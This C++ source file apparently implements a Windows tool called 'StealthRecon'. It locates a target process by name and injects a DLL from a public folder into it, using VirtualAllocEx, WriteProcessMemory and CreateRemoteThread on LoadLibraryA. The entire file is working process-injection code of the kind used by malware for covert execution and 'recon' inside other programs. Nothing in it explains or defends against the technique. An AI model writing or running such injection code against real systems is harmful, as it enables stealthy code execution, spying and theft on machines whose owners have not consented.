#include <windows.h>
#include <tlhelp32.h>
#include <iostream>
#include <string>
#include <algorithm>

using namespace std;

class ProcessFinder {
public:
    DWORD findPID(const string& targetName) {

        HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snapshot == INVALID_HANDLE_VALUE) return 0;

        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(pe);

        if (!Process32First(snapshot, &pe)) {
            CloseHandle(snapshot);
            return 0;
        }

        string lowerTarget = targetName;
        transform(lowerTarget.begin(), lowerTarget.end(), lowerTarget.begin(), ::tolower);

        do {
            string exeName = pe.szExeFile;
            transform(exeName.begin(), exeName.end(), exeName.begin(), ::tolower);

            if (exeName == lowerTarget) {
                DWORD pid = pe.th32ProcessID;
                CloseHandle(snapshot);
                return pid;
            }
        } while (Process32Next(snapshot, &pe));

        CloseHandle(snapshot);
        return 0;
    }
};

class IInjector {
public:
    virtual bool inject(DWORD pid, const string& dllPath) = 0;
    virtual ~IInjector() {}
};

class ClassicInjector : public IInjector {
public:
    bool inject(DWORD pid, const string& dllPath) {

        HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (!hProcess) return false;

        LPVOID mem = VirtualAllocEx(hProcess, NULL, dllPath.size() + 1,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!mem) {
            CloseHandle(hProcess);
            return false;
        }

        if (!WriteProcessMemory(hProcess, mem, dllPath.c_str(), dllPath.size() + 1, NULL)) {
            VirtualFreeEx(hProcess, mem, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return false;
        }

        LPVOID loadLib = (LPVOID)GetProcAddress(
                          GetModuleHandleA("kernel32.dll"), "LoadLibraryA");

        HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                         (LPTHREAD_START_ROUTINE)loadLib, mem, 0, NULL);

        if (!hThread) {
            VirtualFreeEx(hProcess, mem, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return false;
        }

        WaitForSingleObject(hThread, INFINITE);
        cout << "[+] DLL injected into PID: " << pid << endl;

        CloseHandle(hThread);
        VirtualFreeEx(hProcess, mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return true;
    }
};


int main(int argc, char* argv[]) {

    if (argc < 3 || string(argv[1]) != "--target") {
        cout << "Usage: StealthRecon.exe --target <process_name>" << endl;
        return 1;
    }

    string target = argv[2];
    cout << "StealthRecon started..." << endl;
    cout << "Hunting for: " << target << endl;

    ProcessFinder finder;
    DWORD pid = finder.findPID(target);

    if (pid == 0) {
        cout << "Process not found: " << target << endl;
        return 1;
    }

    cout << "Target found: " << target << " (PID: " << pid << ")" << endl;

    IInjector* injector = new ClassicInjector();

    if (!injector->inject(pid, "C:\\Users\\Public\\project.dll")) {
        cout << "Injection failed." << endl;
        delete injector;
        return 1;
    }

    delete injector;
    cout << "Injection complete. Recon running in target process." << endl;
    return 0;
}
